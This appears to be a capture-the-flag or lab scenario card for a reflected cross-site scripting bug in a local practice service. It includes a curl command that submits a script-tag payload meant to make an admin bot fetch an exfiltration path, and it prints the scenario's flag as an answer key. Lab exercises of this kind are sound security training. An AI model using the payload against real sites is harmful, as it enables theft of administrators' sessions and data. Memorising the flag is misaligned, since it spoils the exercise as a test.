# Scenario 026 — Reflected XSS via User-Agent header

**Port:** 8026 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XSS-R-HEADER

Bot follows reported URL with admin cookie. Use /diagnostics with a User-Agent payload — but bot uses requests not browser; pass payload in URL query as a fallback (the emulator scans payloads).
```
curl -d url='http://127.0.0.1:80/diagnostics?ua=<script>fetch("/admin/exfil")</script>' http://localhost:8026/report
```

## Flag
`FLAG{f1ea395f11c29ed5e8fe3414cd03bd26}`
